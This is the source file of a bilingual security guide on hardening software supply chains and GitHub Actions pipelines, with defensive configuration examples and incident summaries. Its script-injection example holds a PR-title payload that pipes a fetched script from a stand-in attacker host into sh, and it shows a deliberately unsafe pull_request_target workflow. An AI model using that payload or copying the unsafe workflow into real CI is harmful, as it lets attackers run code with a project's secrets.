import type { Doc } from '../types'
import learn from './supplyChainLearn'
import { Ext } from './shared'

const LOCKFILE = `# Commit the lockfile. It records the exact version and integrity hash
# of every package, including the ones you never chose directly.
git add package-lock.json

# In CI and production builds, install exactly what the lockfile says.
# npm ci fails if package.json and the lockfile disagree, instead of
# quietly resolving new versions the way npm install can.
npm ci

# Check installed packages against the npm signature and provenance data
npm audit signatures

# List known vulnerabilities; fail the build on high or critical ones
npm audit --audit-level=high`

const MIN_AGE = `# .npmrc (npm 11.10 or later)
# Only install versions that have been public for at least 3 days.
# Most malicious releases are found and removed well within that window.
min-release-age=3`

const DEPENDABOT = `# .github/dependabot.yml
version: 2
updates:
  - package-ecosystem: "npm"
    directory: "/"
    schedule:
      interval: "weekly"
    # Wait before proposing a new version. Security updates ignore this.
    cooldown:
      default-days: 3
      semver-major-days: 14
    groups:
      minor-and-patch:
        update-types: ["minor", "patch"]

  - package-ecosystem: "github-actions"
    directory: "/"
    schedule:
      interval: "weekly"
    cooldown:
      default-days: 7`

const RENOVATE = `// renovate.json
{
  "extends": ["config:recommended", "helpers:pinGitHubActionDigests"],
  "minimumReleaseAge": "3 days"
}`

const SCRIPTS = `# npm 12: dependency install scripts are blocked by default.
# After an install, see which packages wanted to run one:
npm install-scripts ls

# Read what the script does, then approve only the packages that need it.
# Approvals are pinned to the version you reviewed (pkg@1.2.3).
npm install-scripts approve sharp esbuild

# Record an explicit "no" for a package that should never run scripts
npm install-scripts deny some-package

# Fail the install, instead of warning, when an unreviewed script appears
npm ci --strict-allow-scripts

# npm 11 and earlier run every install script unless you opt out:
npm ci --ignore-scripts`

const SCORECARD = `# Check a project's security practices before you depend on it
# (needs a GitHub token in GITHUB_AUTH_TOKEN for API rate limits)
scorecard --repo=github.com/expressjs/express

# Or look the project up on https://scorecard.dev/viewer/`

const PINNED = `# Bad: a tag can be moved to point at different code at any time.
# This is exactly what happened to tj-actions/changed-files in March 2025.
- uses: actions/checkout@v7
- uses: some-org/some-action@main

# Good: a full commit SHA cannot be changed. Keep the version in a comment
# so Dependabot or Renovate can update the SHA and humans can read it.
- uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
- uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0`

const PERMISSIONS = `# .github/workflows/ci.yml
name: ci
on: [push, pull_request]

# Default for every job: read the code, nothing else.
permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false   # don't leave the token in .git/config
      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0
        with:
          node-version: 24
      - run: npm ci
      - run: npm test

  release:
    if: github.ref == 'refs/heads/main'
    needs: test
    runs-on: ubuntu-latest
    # Only this job gets extra rights, and only the ones it uses.
    permissions:
      contents: write
    steps:
      - run: echo "publish here"`

const INJECTION = `# Bad: the PR title is pasted into the shell script before it runs.
# A title like  a"; curl https://evil.example/x | sh; echo "
# becomes part of the command, running with the job's token and secrets.
- name: Greet
  run: echo "Checking \${{ github.event.pull_request.title }}"

# Good: pass untrusted values through an environment variable.
# The shell sees a variable, never code, so quotes in it are harmless.
- name: Greet
  env:
    PR_TITLE: \${{ github.event.pull_request.title }}
  run: echo "Checking $PR_TITLE"`

const PULL_REQUEST_TARGET = `# Dangerous combination: pull_request_target runs with the base repository's
# secrets and a write token, and this step checks out the fork's code and runs it.
on: pull_request_target
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          ref: \${{ github.event.pull_request.head.sha }}   # untrusted code
      - run: npm install && npm test                      # runs it with secrets

# Safer: build and test untrusted code with plain pull_request (no secrets,
# read-only token). Use pull_request_target only for steps that never
# check out or execute the PR's code, such as adding a label.`

const OIDC = `# Deploy to AWS without storing an access key in GitHub.
# GitHub issues a short-lived OIDC token; AWS trusts it only for this
# repository and branch (configured in the IAM role's trust policy).
permissions:
  id-token: write   # allow the job to request the OIDC token
  contents: read

jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: production   # protected: required reviewers, main only
    steps:
      - uses: aws-actions/configure-aws-credentials@dc15517bef6b1d2dbba9c6871a971c61ecfbc08e # v6.3.2
        with:
          role-to-assume: arn:aws:iam::123456789012:role/github-deploy
          aws-region: ap-southeast-1
      - run: aws s3 sync ./dist s3://my-site-bucket`

const ZIZMOR = `# Audit every workflow in the repository for the problems on this page:
# unpinned actions, template injection, excessive permissions,
# dangerous triggers, credentials left in .git/config and more.
pipx install zizmor        # or: brew install zizmor
zizmor .

# Only report the serious findings, for a first pass on an old repository
zizmor --min-severity=high .`

const SBOM = `# Generate a Software Bill of Materials (SBOM) for an image or a directory
syft my-app:1.4.0 -o cyclonedx-json=sbom.cdx.json
syft dir:. -o spdx-json=sbom.spdx.json

# Scan the SBOM, or the image directly, for known vulnerabilities
grype sbom:./sbom.cdx.json
grype my-app:1.4.0 --fail-on high`

const COSIGN = `# Keyless signing with Sigstore: no private key to store or leak.
# In GitHub Actions (with permissions: id-token: write) cosign uses the
# workflow's OIDC identity; locally it opens a browser to sign in.
# Always sign by digest, never by tag.
cosign sign --yes ghcr.io/my-org/my-app@sha256:4f0d...e91a

# Anyone can verify who signed it and from which workflow
cosign verify \\
  --certificate-identity-regexp '^https://github.com/my-org/my-app/\\.github/workflows/release\\.yml@refs/tags/v' \\
  --certificate-oidc-issuer https://token.actions.githubusercontent.com \\
  ghcr.io/my-org/my-app@sha256:4f0d...e91a`

const NPM_PUBLISH = `# .github/workflows/publish.yml — npm trusted publishing (npm CLI 11.5.1+)
# Configure the trusted publisher on npmjs.com first (package Settings →
# Trusted publishing), then delete the old NPM_TOKEN secret.
on:
  release:
    types: [published]

permissions:
  id-token: write   # OIDC: replaces the long-lived npm token
  contents: read

jobs:
  publish:
    runs-on: ubuntu-latest
    environment: npm
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0
        with:
          node-version: 24
          registry-url: https://registry.npmjs.org
      - run: npm ci
      - run: npm test
      # Provenance is generated automatically with trusted publishing.
      # "npm stage publish" instead holds the release until a maintainer
      # approves it with 2FA.
      - run: npm publish`

const DOCKERFILE = `# Build stage: full toolchain, thrown away afterwards
FROM node:24-bookworm-slim@sha256:<digest-you-reviewed> AS build
WORKDIR /app
COPY package.json package-lock.json ./
RUN npm ci
COPY . .
RUN npm run build && npm prune --omit=dev

# Runtime stage: no shell, no package manager, runs as non-root
FROM gcr.io/distroless/nodejs24-debian13:nonroot@sha256:<digest-you-reviewed>
WORKDIR /app
COPY --from=build /app/node_modules ./node_modules
COPY --from=build /app/dist ./dist
CMD ["dist/server.js"]`

const TRIVY = `# Find the digest to pin
docker buildx imagetools inspect node:24-bookworm-slim

# Scan the built image; fail CI on fixable high and critical issues
trivy image --severity HIGH,CRITICAL --ignore-unfixed --exit-code 1 my-app:1.4.0

# Scan the repository too: lockfiles, Dockerfiles, IaC and leaked secrets
trivy fs --scanners vuln,misconfig,secret .`

const references = [
  {
    href: 'https://slsa.dev/spec/v1.1/levels',
    en: 'SLSA v1.1: security levels',
    km: 'SLSA v1.1: កម្រិតសុវត្ថិភាព',
  },
  {
    href: 'https://docs.github.com/en/actions/reference/security/secure-use',
    en: 'GitHub Actions: secure use reference',
    km: 'GitHub Actions: ឯកសារយោងការប្រើប្រាស់ដោយសុវត្ថិភាព',
  },
  {
    href: 'https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/',
    en: 'GitHub Security Lab: preventing pwn requests',
    km: 'GitHub Security Lab: ការការពារ pwn requests',
  },
  {
    href: 'https://docs.github.com/en/actions/concepts/security/openid-connect',
    en: 'GitHub Actions: OpenID Connect',
    km: 'GitHub Actions: OpenID Connect',
  },
  {
    href: 'https://docs.github.com/en/actions/how-tos/deploy/configure-and-manage-deployments/manage-environments',
    en: 'GitHub Actions: managing environments',
    km: 'GitHub Actions: ការគ្រប់គ្រង environments',
  },
  {
    href: 'https://docs.zizmor.sh/',
    en: 'zizmor: static analysis for GitHub Actions',
    km: 'zizmor: ការវិភាគ static សម្រាប់ GitHub Actions',
  },
  {
    href: 'https://docs.npmjs.com/cli/v12/commands/npm-ci',
    en: 'npm ci',
    km: 'npm ci',
  },
  {
    href: 'https://docs.npmjs.com/cli/v12/commands/npm-install-scripts',
    en: 'npm install-scripts (allowScripts)',
    km: 'npm install-scripts (allowScripts)',
  },
  {
    href: 'https://docs.npmjs.com/cli/v12/using-npm/config',
    en: 'npm config: min-release-age, ignore-scripts',
    km: 'npm config: min-release-age, ignore-scripts',
  },
  {
    href: 'https://docs.npmjs.com/trusted-publishers',
    en: 'npm trusted publishing',
    km: 'npm trusted publishing',
  },
  {
    href: 'https://docs.npmjs.com/generating-provenance-statements',
    en: 'npm provenance statements',
    km: 'npm provenance statements',
  },
  {
    href: 'https://docs.npmjs.com/staged-publishing',
    en: 'npm staged publishing',
    km: 'npm staged publishing',
  },
  {
    href: 'https://docs.github.com/en/code-security/reference/supply-chain-security/dependabot-options-reference',
    en: 'Dependabot options reference (cooldown)',
    km: 'ឯកសារយោង options របស់ Dependabot (cooldown)',
  },
  {
    href: 'https://docs.renovatebot.com/configuration-options/',
    en: 'Renovate configuration options (minimumReleaseAge)',
    km: 'Options កំណត់រចនាសម្ព័ន្ធ Renovate (minimumReleaseAge)',
  },
  {
    href: 'https://scorecard.dev/',
    en: 'OpenSSF Scorecard',
    km: 'OpenSSF Scorecard',
  },
  {
    href: 'https://docs.sigstore.dev/cosign/signing/overview/',
    en: 'Sigstore cosign: signing',
    km: 'Sigstore cosign: ការចុះហត្ថលេខា',
  },
  {
    href: 'https://docs.sigstore.dev/cosign/verifying/verify/',
    en: 'Sigstore cosign: verifying',
    km: 'Sigstore cosign: ការផ្ទៀងផ្ទាត់',
  },
  {
    href: 'https://cyclonedx.org/',
    en: 'CycloneDX SBOM standard',
    km: 'ស្តង់ដារ SBOM CycloneDX',
  },
  {
    href: 'https://github.com/anchore/syft',
    en: 'Syft (SBOM generator)',
    km: 'Syft (កម្មវិធីបង្កើត SBOM)',
  },
  {
    href: 'https://github.com/anchore/grype',
    en: 'Grype (vulnerability scanner)',
    km: 'Grype (កម្មវិធីស្កេនភាពងាយរងគ្រោះ)',
  },
  {
    href: 'https://trivy.dev/',
    en: 'Trivy',
    km: 'Trivy',
  },
  {
    href: 'https://github.com/GoogleContainerTools/distroless',
    en: 'Distroless container images',
    km: 'Distroless container images',
  },
  {
    href: 'https://www.cisa.gov/news-events/alerts/2025/09/23/widespread-supply-chain-compromise-impacting-npm-ecosystem',
    en: 'CISA: Shai-Hulud npm worm (2025)',
    km: 'CISA: Worm Shai-Hulud លើ npm (2025)',
  },
  {
    href: 'https://www.cisa.gov/news-events/alerts/2025/03/18/supply-chain-compromise-third-party-tj-actionschanged-files-cve-2025-30066-and-reviewdogaction',
    en: 'CISA: tj-actions/changed-files compromise (2025)',
    km: 'CISA: ការលួចចូល tj-actions/changed-files (2025)',
  },
  {
    href: 'https://www.cisa.gov/news-events/alerts/2024/03/29/reported-supply-chain-compromise-affecting-xz-utils-data-compression-library-cve-2024-3094',
    en: 'CISA: xz-utils backdoor, CVE-2024-3094',
    km: 'CISA: Backdoor ក្នុង xz-utils, CVE-2024-3094',
  },
  {
    href: 'https://about.codecov.io/security-update/',
    en: 'Codecov: Bash Uploader security update (2021)',
    km: 'Codecov: ការជូនដំណឹងសុវត្ថិភាព Bash Uploader (2021)',
  },
  {
    href: 'https://www.cisa.gov/news-events/directives/ed-21-01-mitigate-solarwinds-orion-code-compromise',
    en: 'CISA ED 21-01: SolarWinds Orion compromise',
    km: 'CISA ED 21-01: ការលួចចូល SolarWinds Orion',
  },
  {
    href: 'https://blog.npmjs.org/post/180565383195/details-about-the-event-stream-incident',
    en: 'npm blog: the event-stream incident (2018)',
    km: 'npm blog: ឧប្បត្តិហេតុ event-stream (2018)',
  },
]

export const supplyChainDoc: Doc = {
  id: 'doc-security-supply-chain',
  slug: 'security-supply-chain',
  title: {
    en: 'Supply Chain and CI/CD Security',
    km: 'សុវត្ថិភាព Supply Chain និង CI/CD',
  },
  categoryId: 'security-advanced',
  body: {
    en: (
      <>
        <p className="doc__lede">
          Most of the code you ship was written by someone else: hundreds of
          npm or Maven packages, a base container image, and the GitHub Actions
          that build and deploy it all. A supply chain attack breaks into one
          of those instead of into you, and reaches every project that trusts
          it. This page shows how such attacks have actually happened, then
          how to harden each link: dependencies, the CI pipeline, the
          artifacts you publish and the images you run.
        </p>

        {learn.en.top}

        <div className="doc__note">
          The quickest wins are on this page in sections 3 and 4: commit your
          lockfile and use <code>npm ci</code>, pin GitHub Actions to commit
          SHAs, give workflows <code>permissions: contents: read</code> by
          default, and never paste <code>{'${{ github.event.* }}'}</code>{' '}
          values straight into a <code>run:</code> script.
        </div>

        <h2>1. What a supply chain attack is</h2>
        <p>
          Your software has a chain of trust: the authors of your dependencies,
          the registries that host them, the tools and actions that build your
          code, and the place your artifacts are published. An attacker who
          controls any link can add code that you then build, sign and ship
          yourself. Common routes in are:
        </p>
        <ul>
          <li>
            <strong>Taking over a maintainer account</strong> through phishing
            or a stolen token, then publishing a malicious version.
          </li>
          <li>
            <strong>Becoming a maintainer</strong> by offering help on a tired
            one-person project, then slowly adding a backdoor.
          </li>
          <li>
            <strong>Typosquatting</strong>: publishing <code>expresss</code> or{' '}
            <code>reqeusts</code> and waiting for someone to mistype.
          </li>
          <li>
            <strong>Compromising the build</strong>: changing a CI script, an
            action or the build server so that clean source produces a
            poisoned artifact.
          </li>
          <li>
            <strong>Stealing CI secrets</strong> so the attacker can publish
            or deploy as you.
          </li>
        </ul>

        <h2>2. Real incidents and what they teach</h2>
        <div className="doc__table">
          <table>
            <thead>
              <tr>
                <th>Incident</th>
                <th>What happened</th>
                <th>Lesson</th>
              </tr>
            </thead>
            <tbody>
              <tr>
                <td>event-stream (2018)</td>
                <td>
                  A new volunteer maintainer added <code>flatmap-stream</code>{' '}
                  as a dependency. A later version carried code that targeted
                  the Copay Bitcoin wallet&apos;s build and stole keys from
                  large wallets.
                </td>
                <td>
                  Ownership changes are a risk signal. Lockfiles and reviewing
                  new transitive dependencies matter.
                </td>
              </tr>
              <tr>
                <td>SolarWinds Orion (2020)</td>
                <td>
                  Attackers got into the vendor&apos;s build system, so signed,
                  official Orion updates (versions 2019.4 through 2020.2.1 HF1)
                  contained a backdoor that reached thousands of customers.
                </td>
                <td>
                  A valid signature only proves who built something, not that
                  the build was clean. Harden and isolate build systems.
                </td>
              </tr>
              <tr>
                <td>Codecov (2021)</td>
                <td>
                  From 31 January 2021, a leaked storage key let an attacker
                  modify the Bash Uploader script that thousands of CI
                  pipelines downloaded and ran. It sent their environment
                  variables, including secrets, to the attacker. It was found
                  on 1 April.
                </td>
                <td>
                  Never <code>curl | bash</code> unverified scripts in CI.
                  Assume anything in CI&apos;s environment can leak; keep
                  secrets short-lived.
                </td>
              </tr>
              <tr>
                <td>xz-utils (2024, CVE-2024-3094)</td>
                <td>
                  After about two years of building trust as a co-maintainer,
                  an attacker hid a backdoor in the release tarballs of xz 5.6.0
                  and 5.6.1, aimed at SSH servers. An engineer noticed slower
                  SSH logins and caught it before most stable distributions
                  shipped it.
                </td>
                <td>
                  Release tarballs can differ from the Git source. Reproducible
                  builds and funding overworked maintainers are security work.
                </td>
              </tr>
              <tr>
                <td>tj-actions/changed-files (2025, CVE-2025-30066)</td>
                <td>
                  On 14 and 15 March 2025, the action&apos;s version tags (v1
                  through v45.0.7) were moved to a malicious commit that printed
                  CI secrets into the build logs of every workflow that used
                  it, which are public for public repositories.
                </td>
                <td>
                  Tags can be moved; commit SHAs cannot. Pin actions to full
                  SHAs.
                </td>
              </tr>
              <tr>
                <td>Shai-Hulud npm worm (2025)</td>
                <td>
                  A self-replicating worm compromised over 500 npm packages. It
                  stole GitHub tokens and cloud keys from developer machines and
                  CI, then used stolen npm credentials to publish infected
                  versions of the victims&apos; own packages.
                </td>
                <td>
                  Install scripts run with your credentials. Block them by
                  default, delay brand-new versions, and replace long-lived
                  publish tokens with trusted publishing.
                </td>
              </tr>
            </tbody>
          </table>
        </div>

        <h2>3. Dependencies</h2>
        <h3>Lockfiles and reproducible installs</h3>
        <p>
          A version range like <code>^4.21.0</code> means a different install
          tomorrow can pull a version nobody has reviewed. The lockfile pins
          every package, direct and transitive, to an exact version and an
          integrity hash. Commit it, and install from it in CI:
        </p>
        <pre>
          <code>{LOCKFILE}</code>
        </pre>
        <p>
          The same idea applies elsewhere: <code>pnpm-lock.yaml</code> with{' '}
          <code>pnpm install --frozen-lockfile</code>,{' '}
          <code>yarn.lock</code> with <code>yarn install --immutable</code>,{' '}
          <code>pubspec.lock</code> for Flutter apps, and Gradle dependency
          locking or Maven&apos;s exact versions for Java.
        </p>

        <h3>Let new versions age before you take them</h3>
        <p>
          Malicious releases are usually spotted and removed within hours or a
          few days. Waiting a few days before adopting a new version avoids
          most of them at almost no cost. You can set this in npm itself, in
          Dependabot or in Renovate:
        </p>
        <pre>
          <code>{MIN_AGE}</code>
        </pre>
        <pre>
          <code>{DEPENDABOT}</code>
        </pre>
        <pre>
          <code>{RENOVATE}</code>
        </pre>
        <p>
          Dependabot already applies a default 3-day cooldown to version
          updates. Security updates skip the cooldown, so you still get urgent
          fixes straight away.
        </p>

        <h3>Install scripts</h3>
        <p>
          A package&apos;s <code>preinstall</code>, <code>install</code> and{' '}
          <code>postinstall</code> scripts run on your machine or CI runner
          during <code>npm install</code>, with access to your files, tokens
          and network. That is how Shai-Hulud spread. Since npm 12, dependency
          install scripts are blocked by default and you approve the few that
          need them (usually native modules such as <code>sharp</code> or{' '}
          <code>esbuild</code>); the approvals live in an{' '}
          <code>allowScripts</code> field in <code>package.json</code>:
        </p>
        <pre>
          <code>{SCRIPTS}</code>
        </pre>
        <p>
          On npm 11 and earlier, <code>--ignore-scripts</code> (or{' '}
          <code>npm config set ignore-scripts true</code>) is the blunt
          equivalent. It blocks every script, so packages that need a build
          step will be broken until you run <code>npm rebuild &lt;pkg&gt;</code>{' '}
          for them. Upgrading npm is the better fix.
        </p>

        <h3>Choosing and auditing packages</h3>
        <ul>
          <li>
            Before adding a dependency, check the exact name on the registry,
            its download count, repository link, release history and
            maintainers. A brand-new package with a name one letter away from
            a popular one is a red flag.
          </li>
          <li>
            Prefer fewer dependencies. A 10-line helper you write yourself
            cannot be hijacked.
          </li>
          <li>
            Run <code>npm audit</code> in CI and read the{' '}
            <strong>Dependency review</strong> in pull requests. For Java, use
            OWASP Dependency-Check or Dependabot for Maven and Gradle.
          </li>
          <li>
            OpenSSF Scorecard rates a project&apos;s practices: branch
            protection, code review, pinned dependencies, signed releases,
            and so on.
          </li>
        </ul>
        <pre>
          <code>{SCORECARD}</code>
        </pre>

        <h2>4. Hardening GitHub Actions</h2>
        <h3>Pin actions to commit SHAs</h3>
        <p>
          <code>uses: owner/action@v4</code> runs whatever that tag points to
          today. Whoever controls the repository, including an attacker who
          stole its maintainer&apos;s token, can move the tag. A full 40-character
          commit SHA is immutable:
        </p>
        <pre>
          <code>{PINNED}</code>
        </pre>
        <p>
          Dependabot (<code>github-actions</code> ecosystem) and Renovate
          (<code>helpers:pinGitHubActionDigests</code>) keep pinned SHAs up to
          date, so pinning does not mean falling behind.
        </p>

        <h3>Least-privilege tokens</h3>
        <p>
          Every job gets a <code>GITHUB_TOKEN</code>. Set the workflow default
          to read-only and grant extra scopes only to the job that needs them.
          Also set the repository default (Settings → Actions → General →
          Workflow permissions) to read-only.
        </p>
        <pre>
          <code>{PERMISSIONS}</code>
        </pre>

        <h3>Script injection</h3>
        <p>
          <code>{'${{ }}'}</code> expressions are replaced with text before
          the shell runs. If that text comes from an attacker, such as an
          issue title, PR title, branch name or commit message, it becomes
          code:
        </p>
        <pre>
          <code>{INJECTION}</code>
        </pre>
        <p>
          Treat everything under <code>github.event</code> that a user can
          type, plus <code>github.head_ref</code>, as untrusted.
        </p>

        <h3>Dangerous triggers</h3>
        <p>
          <code>pull_request</code> from a fork runs without your secrets and
          with a read-only token, which is safe. <code>pull_request_target</code>{' '}
          and <code>workflow_run</code> run in the context of your repository,
          with secrets. Combining them with a checkout of the PR&apos;s code is
          the classic &ldquo;pwn request&rdquo;:
        </p>
        <pre>
          <code>{PULL_REQUEST_TARGET}</code>
        </pre>

        <h3>OIDC instead of stored cloud keys</h3>
        <p>
          A cloud access key stored as a GitHub secret works from anywhere,
          forever, until someone rotates it. With OpenID Connect, the job asks
          GitHub for a signed token, the cloud provider checks which repository,
          branch and environment it came from, and hands back credentials
          that expire within the hour. AWS, Google Cloud, Azure, Vercel and
          npm all support it.
        </p>
        <pre>
          <code>{OIDC}</code>
        </pre>
        <p>
          A protected <strong>environment</strong> adds required reviewers, a
          wait timer and a branch restriction before a deployment job can
          start or read that environment&apos;s secrets.
        </p>

        <h3>Lint your workflows</h3>
        <p>
          <code>zizmor</code> checks workflow files for everything in this
          section and can run in CI:
        </p>
        <pre>
          <code>{ZIZMOR}</code>
        </pre>

        <h2>5. Artifacts: SBOMs, signatures and provenance</h2>
        <h3>Know what you ship: SBOMs</h3>
        <p>
          A Software Bill of Materials lists every component in a build. When
          the next xz-style incident lands, an SBOM answers &ldquo;are we
          affected?&rdquo; in minutes instead of days. CycloneDX and SPDX are
          the two standard formats.
        </p>
        <pre>
          <code>{SBOM}</code>
        </pre>

        <h3>Sign what you publish</h3>
        <p>
          Sigstore&apos;s <code>cosign</code> signs container images and
          files without long-lived keys. The signature is tied to an identity,
          for example &ldquo;the <code>release.yml</code> workflow in{' '}
          <code>my-org/my-app</code>&rdquo;, and recorded in a public
          transparency log.
        </p>
        <pre>
          <code>{COSIGN}</code>
        </pre>

        <h3>npm: trusted publishing and provenance</h3>
        <p>
          A long-lived npm token in CI is exactly what Shai-Hulud harvested.
          Trusted publishing replaces it with OIDC: npm accepts publishes only
          from the workflow you named, and automatically attaches a provenance
          statement that links the package to its source commit and build.
          Users can check it with <code>npm audit signatures</code>.
        </p>
        <pre>
          <code>{NPM_PUBLISH}</code>
        </pre>
        <p>
          For more control, allow the trusted publisher only to{' '}
          <code>npm stage publish</code>: CI uploads the release, and it goes
          live only after a maintainer approves it with 2FA. Once trusted
          publishing works, set the package to disallow token-based publishing.
        </p>

        <h3>SLSA levels</h3>
        <p>
          SLSA (Supply-chain Levels for Software Artifacts) is a checklist for
          how trustworthy a build is. Its v1.1 build track has four levels:
        </p>
        <div className="doc__table">
          <table>
            <thead>
              <tr>
                <th>Level</th>
                <th>Requires</th>
                <th>Protects against</th>
              </tr>
            </thead>
            <tbody>
              <tr>
                <td>Build L0</td>
                <td>Nothing</td>
                <td>Nothing</td>
              </tr>
              <tr>
                <td>Build L1</td>
                <td>Provenance exists showing how the package was built</td>
                <td>Mistakes; makes builds documented and debuggable</td>
              </tr>
              <tr>
                <td>Build L2</td>
                <td>Signed provenance generated by a hosted build platform</td>
                <td>Tampering after the build</td>
              </tr>
              <tr>
                <td>Build L3</td>
                <td>A hardened build platform that isolates runs and protects signing keys</td>
                <td>Tampering during the build, including by other builds</td>
              </tr>
            </tbody>
          </table>
        </div>
        <p>
          npm trusted publishing from GitHub-hosted runners, or GitHub artifact
          attestations, get most projects to Build L2 with a few lines of
          YAML.
        </p>

        <h2>6. Container base images</h2>
        <p>
          Every package in your base image is something to patch and something
          an attacker can use. Use small images, build in one stage and run in
          another, and pin by digest so a re-pushed tag cannot change what you
          build on:
        </p>
        <pre>
          <code>{DOCKERFILE}</code>
        </pre>
        <p>
          Distroless images contain only the runtime and its libraries: no
          shell, no package manager. Debugging is harder, so use the{' '}
          <code>:debug</code> variants locally. Scan images in CI and rebuild
          regularly to pick up base-image fixes; Dependabot can update pinned
          digests in Dockerfiles too.
        </p>
        <pre>
          <code>{TRIVY}</code>
        </pre>

        {learn.en.bottom}

        <h2>Checklist</h2>
        <ul>
          <li>Lockfiles are committed, and CI installs with <code>npm ci</code> or the equivalent.</li>
          <li>New dependency versions wait a few days (<code>min-release-age</code>, Dependabot <code>cooldown</code> or Renovate <code>minimumReleaseAge</code>).</li>
          <li>Dependency install scripts are blocked unless reviewed and approved.</li>
          <li>New dependencies are checked for typosquatting, ownership and maintenance before they are added.</li>
          <li><code>npm audit</code> or a dependency scanner runs in CI.</li>
          <li>Every third-party action is pinned to a full commit SHA, kept current by Dependabot or Renovate.</li>
          <li>Workflows default to <code>permissions: contents: read</code>; jobs ask only for what they use.</li>
          <li>No <code>{'${{ github.event.* }}'}</code> value is pasted directly into a <code>run:</code> script.</li>
          <li><code>pull_request_target</code> never checks out or runs PR code.</li>
          <li>Cloud and npm access from CI uses OIDC, not stored long-lived keys.</li>
          <li>Production deployments use a protected environment with required reviewers.</li>
          <li><code>zizmor</code> runs on workflow changes.</li>
          <li>Releases have an SBOM, a signature or provenance, and published packages use trusted publishing.</li>
          <li>Container images are minimal, pinned by digest, non-root and scanned in CI.</li>
        </ul>

        <div className="doc__refs">
          <h2>Official references</h2>
          <ul>
            {references.map((item) => (
              <li key={item.href}>
                <Ext href={item.href}>{item.en}</Ext>
              </li>
            ))}
          </ul>
        </div>
      </>
    ),
    km: (
      <>
        <p className="doc__lede">
          កូដភាគច្រើនដែលអ្នកបញ្ចេញ ត្រូវបានសរសេរដោយអ្នកដទៃ៖ npm ឬ Maven packages
          រាប់រយ, base container image មួយ និង GitHub Actions ដែល build និង deploy
          វាទាំងអស់។ ការវាយប្រហារ supply chain លួចចូលទៅក្នុងផ្នែកណាមួយក្នុងចំណោមទាំងនោះ
          ជំនួសឱ្យការលួចចូលមកអ្នកផ្ទាល់ ហើយទៅដល់គ្រប់ project ដែលទុកចិត្តវា។
          ទំព័រនេះបង្ហាញពីរបៀបដែលការវាយប្រហារបែបនេះបានកើតឡើងពិតៗ
          បន្ទាប់មករបៀបពង្រឹងគ្រប់ផ្នែក៖ dependencies, CI pipeline, artifacts
          ដែលអ្នកបោះពុម្ពផ្សាយ និង images ដែលអ្នកដំណើរការ។
        </p>

        {learn.km.top}

        <div className="doc__note">
          អ្វីដែលទទួលផលលឿនបំផុតគឺនៅផ្នែកទី 3 និងទី 4៖ commit lockfile របស់អ្នក
          ហើយប្រើ <code>npm ci</code>, pin GitHub Actions ទៅ commit SHA,
          ផ្តល់ <code>permissions: contents: read</code> ជាលំនាំដើមដល់ workflows
          ហើយកុំបិទភ្ជាប់តម្លៃ <code>{'${{ github.event.* }}'}</code>{' '}
          ដោយផ្ទាល់ចូលទៅក្នុង script <code>run:</code> ឱ្យសោះ។
        </div>

        <h2>1. តើការវាយប្រហារ supply chain ជាអ្វី</h2>
        <p>
          Software របស់អ្នកមានខ្សែសង្វាក់នៃការទុកចិត្ត៖ អ្នកនិពន្ធ dependencies,
          registries ដែលផ្ទុកពួកវា, ឧបករណ៍ និង actions ដែល build កូដរបស់អ្នក
          និងកន្លែងដែល artifacts របស់អ្នកត្រូវបានបោះពុម្ពផ្សាយ។ អ្នកវាយប្រហារដែលគ្រប់គ្រងបាន
          ផ្នែកណាមួយ អាចបន្ថែមកូដដែលអ្នកខ្លួនឯង build, ចុះហត្ថលេខា និងបញ្ចេញ។
          ផ្លូវចូលទូទៅមាន៖
        </p>
        <ul>
          <li>
            <strong>ដណ្តើមយក account របស់ maintainer</strong> តាមរយៈ phishing
            ឬ token ដែលត្រូវបានលួច រួចបោះពុម្ពផ្សាយ version ព្យាបាទ។
          </li>
          <li>
            <strong>ក្លាយជា maintainer</strong> ដោយផ្តល់ជំនួយដល់ project ដែលមានមនុស្សតែម្នាក់
            ហើយនឿយហត់ រួចបន្ថែម backdoor បន្តិចម្តងៗ។
          </li>
          <li>
            <strong>Typosquatting</strong>៖ បោះពុម្ពផ្សាយ <code>expresss</code> ឬ{' '}
            <code>reqeusts</code> ហើយរង់ចាំនរណាម្នាក់វាយខុស។
          </li>
          <li>
            <strong>លួចចូល build</strong>៖ ផ្លាស់ប្តូរ CI script, action ឬ build server
            ដើម្បីឱ្យ source ស្អាតបង្កើតបាន artifact ដែលមានពុល។
          </li>
          <li>
            <strong>លួច CI secrets</strong> ដើម្បីឱ្យអ្នកវាយប្រហារអាចបោះពុម្ពផ្សាយ
            ឬ deploy ក្នុងនាមអ្នក។
          </li>
        </ul>

        <h2>2. ឧប្បត្តិហេតុពិត និងមេរៀនដែលវាបង្រៀន</h2>
        <div className="doc__table">
          <table>
            <thead>
              <tr>
                <th>ឧប្បត្តិហេតុ</th>
                <th>អ្វីដែលបានកើតឡើង</th>
                <th>មេរៀន</th>
              </tr>
            </thead>
            <tbody>
              <tr>
                <td>event-stream (2018)</td>
                <td>
                  Maintainer ស្ម័គ្រចិត្តថ្មីម្នាក់បានបន្ថែម <code>flatmap-stream</code>{' '}
                  ជា dependency។ Version ក្រោយមកមានកូដដែលផ្តោតលើការ build
                  របស់កាបូប Bitcoin Copay ហើយលួច keys ពីកាបូបធំៗ។
                </td>
                <td>
                  ការផ្លាស់ប្តូរម្ចាស់គឺជាសញ្ញាហានិភ័យ។ Lockfiles និងការពិនិត្យ
                  transitive dependencies ថ្មីមានសារៈសំខាន់។
                </td>
              </tr>
              <tr>
                <td>SolarWinds Orion (2020)</td>
                <td>
                  អ្នកវាយប្រហារបានចូលទៅក្នុងប្រព័ន្ធ build របស់អ្នកលក់ ដូច្នេះ updates
                  Orion ផ្លូវការដែលមានហត្ថលេខា (versions 2019.4 ដល់ 2020.2.1 HF1)
